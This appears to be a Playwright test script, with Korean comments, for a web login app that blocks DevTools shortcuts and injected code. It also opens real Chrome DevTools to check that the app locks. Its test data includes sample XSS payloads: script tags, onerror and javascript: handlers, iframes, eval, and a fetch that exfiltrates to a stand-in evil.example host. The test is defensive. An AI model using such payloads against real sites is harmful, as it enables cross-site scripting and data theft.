# 웹 보안 시험: 끼워 넣은 코드 차단 + 진짜 크롬 개발자 도구 열기/닫기 (가상 화면)
import asyncio,re,sys,http.server
src=open('/home/claude/test/weblogin.py').read().split('async def main():')[0];exec(src)
KEYS="()=>{const r=[];for(const [k,c,m,s] of [['F12','F12',0,0],['I','KeyI',1,1],['J','KeyJ',1,1],['C','KeyC',1,1],['u','KeyU',1,0],['s','KeyS',1,0],['c','KeyC',1,0],['v','KeyV',1,0],['a','KeyA',0,0]]){const e=new KeyboardEvent('keydown',{key:k,code:c,ctrlKey:!!m,shiftKey:!!s,bubbles:true,cancelable:true});document.body.dispatchEvent(e);r.push(e.defaultPrevented)}return r}"
WANT=[True]*6+[False]*3
INJ="""async()=>{const r=[];window.__pwn=0;const s=document.createElement('script');s.textContent='window.__pwn=1';document.head.appendChild(s);r.push(window.__pwn);
 const x=document.createElement('script');x.src='https://evil.example/x.js';document.body.appendChild(x);const j=document.createElement('script');j.src='https://cdn.jsdelivr.net/npm/evil@1/x.js';document.body.appendChild(j);
 const d=document.createElement('div');d.innerHTML='<img src=x onerror="window.__pwn=2"><iframe src="https://evil.example/"></iframe><iframe srcdoc="<script>parent.__pwn=3<\\/script>"></iframe><a id=jl href="javascript:window.__pwn=4">x</a>';document.body.appendChild(d);d.querySelector('#jl').click();
 let ev=await new Promise(z=>setTimeout(()=>{let v=0;try{(0,eval)('1');v=1}catch(e){}try{new Function('return 1')();v+=2}catch(e){}z(v)},30));
 let out=0;try{await fetch('https://evil.example/steal?x=1',{mode:'no-cors'});out=1}catch(e){}
 await new Promise(z=>setTimeout(z,600));r.push(window.__pwn,ev,out,document.querySelectorAll('script[src*=evil],iframe[src*=evil]').length);d.remove();return r}"""
async def main():
  sql('truncate web_priv.users cascade; truncate web_priv.tries;')
  async with async_playwright() as p:
    b=await p.chromium.launch(headless=False,args=['--autoplay-policy=no-user-gesture-required']);c=await b.new_context(viewport={'width':390,'height':844},locale='ko-KR',service_workers='block')
    bad=[]
    async def rt(r):
        if '127.0.0.1' in r.request.url or r.request.url.startswith('blob:'):return await r.continue_()
        if 'evil' in r.request.url:bad.append(r.request.url)
        await r.abort()
    await c.route('**/*',rt);await c.route('https://rcntvjtlmrircjcynuiv.supabase.co/**',api);q=await c.new_page();er=[];q.on('pageerror',lambda e:er.append(str(e)))
    await q.goto(U);await q.wait_for_selector('#m:not([hidden])')
    ok('login: shortcuts blocked, copy/paste/typing fine',await q.evaluate(KEYS)==WANT,await q.evaluate(KEYS));r=await q.evaluate(INJ);ok('login: injected code never runs',r==[0,0,0,0,0],r)
    ok('secrets not reachable from outside',await q.evaluate("[typeof ses,typeof rpc,typeof getS]")==['undefined']*3)
    await q.click('#tUp');await q.fill('#id','minu');await q.fill('#pw','happy2026!');await q.fill('#pw2','happy2026!');await q.check('#keep');await q.click('#go');await q.wait_for_selector('#rec:not([hidden])');await q.check('#recOk');await q.click('#recGo')
    app=lambda:WF(q,'window.__ready===true&&!!document.getElementById("awB")');await app();await q.wait_for_timeout(1500)
    ok('app opens with the strict rules, no errors',not er,er);ok('app: login token not left in page variables',await q.evaluate("typeof window.__HMW+typeof window.__hmwG")=='undefinedundefined')
    ok('app: shortcuts blocked',await q.evaluate(KEYS)==WANT);r=await q.evaluate(INJ);ok('app: injected code never runs',r==[0,0,0,0,0],r)
    await q.click('#awB');s=await q.inner_text('#awS');ok('account panel shows what was blocked','건을 막았어요' in s,s);await q.screenshot(path='/tmp/w/s_acct.png');await q.click('#aw [data-a=x]')
    await q.click('#mPlay');await q.wait_for_timeout(800)
    # 도구 두 개
    for k,card in(('player','playerCard'),('clock','clockCard')):
        await q.click('#fold_apps');await q.wait_for_timeout(500);await q.click('#'+card);await q.wait_for_timeout(1200);f=[x for x in q.frames if x!=q.main_frame][-1]
        ok(f'{k}: shortcuts blocked inside too',await f.evaluate(KEYS)==WANT)
        if k=='clock':
            ok('clock: running, mini game hidden',await f.evaluate("getComputedStyle(document.getElementById('game-open-btn')).display")=='none' and await f.evaluate("typeof window.pressPin")=='function')
            r=await f.evaluate("()=>{let g=[];for(const n of ['pressPin','clearPin','closePinModal']){const o=window[n];window[n]=(...a)=>{g.push([n,...a])}}document.querySelectorAll('[data-oc]').forEach(b=>/Pin/.test(b.dataset.oc)&&b.click());return g}");ok('clock: its buttons still work',len(r)==12 and ['pressPin','7'] in r and ['clearPin'] in [x[:1] for x in r],r);await q.screenshot(path='/tmp/w/s_clock.png')
        else:ok('player: running',await f.evaluate("!!document.getElementById('play').onclick"))
        await q.click('#tlX');await q.wait_for_timeout(300)
    # 오래 켜 둬도 잘못 잠기지 않는지: 무거운 작업 + 숨김
    await q.evaluate("()=>{const t=performance.now();while(performance.now()-t<4000);}");await q.wait_for_timeout(5000);ok('no false alarm after a 4s busy page',await q.evaluate("!!document.getElementById('home')"))
    q2=await c.new_page();await q2.goto('about:blank');await q2.bring_to_front();await q.wait_for_timeout(4000);await q.bring_to_front();await q.wait_for_timeout(2500);ok('no false alarm after switching tabs',await q.evaluate("!!document.getElementById('home')"));await b.close()
    # 진짜 개발자 도구: 크롬이 열린 채 시작 → 도구 창만 닫기
    import tempfile,subprocess
    ch=subprocess.Popen([p.chromium.executable_path,'--no-sandbox','--no-first-run','--user-data-dir='+tempfile.mkdtemp(),'--remote-debugging-port=9333','--auto-open-devtools-for-tabs','--window-size=1300,900','about:blank'],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    try:
        await asyncio.sleep(5);b=await p.chromium.connect_over_cdp('http://127.0.0.1:9333');c=b.contexts[0];await c.route('https://rcntvjtlmrircjcynuiv.supabase.co/**',api);q=next(x for x in c.pages if not x.url.startswith('devtools'))
        cd=await b.new_browser_cdp_session();tg=lambda:cd.send('Target.getTargets',{'filter':[{}]})
        n=[t for t in (await tg())['targetInfos'] if t['url'].startswith('devtools://')];print('  devtools windows',len(n))
        await q.goto(U);t=time.time();await q.wait_for_selector('#dev:not([hidden])',timeout=15000);ok(f'real DevTools open -> locked after {time.time()-t:.1f}s, login form hidden',not await q.is_visible('#m'));await q.screenshot(path='/tmp/w/s_dev.png')
        for t in [t for t in (await tg())['targetInfos'] if t['url'].startswith('devtools://')]:
            try:await cd.send('Target.closeTarget',{'targetId':t['targetId']})
            except Exception:pass
        await q.wait_for_selector('#m:not([hidden])',timeout=15000);ok('DevTools closed -> opens again by itself',await q.is_hidden('#dev'))
        await q.fill('#id','minu');await q.fill('#pw','happy2026!');await q.check('#keep');await q.click('#go');await app2(q);await q.wait_for_timeout(3000);ok('normal use in the same browser',await q.evaluate("!!document.getElementById('home')"))
        await q.click('#mPlay');await q.wait_for_timeout(800)
        me=[t for t in (await tg())['targetInfos'] if t['type']=='page' and U in t['url']][0]['targetId'];await cd.send('Target.openDevTools',{'targetId':me});t=time.time()
        await q.wait_for_selector('#dev:not([hidden])',timeout=15000);ok(f'DevTools opened while using the app -> locked in {time.time()-t:.1f}s, app gone from page',await q.evaluate("!document.getElementById('home')"))
        for t in [t for t in (await tg())['targetInfos'] if t['url'].startswith('devtools://')]:
            try:await cd.send('Target.closeTarget',{'targetId':t['targetId']})
            except Exception:pass
        await app2(q);await q.wait_for_timeout(2500);await q.click('#awB');ok('closed -> app returns without logging in again; count is 0 in normal use','막은 외부 코드 없음' in await q.inner_text('#awS'),await q.inner_text('#awS'))
    finally:ch.terminate()
async def app2(q):await WF(q,'window.__ready===true&&!!document.getElementById("awB")')
asyncio.run(main());print('fails',F)
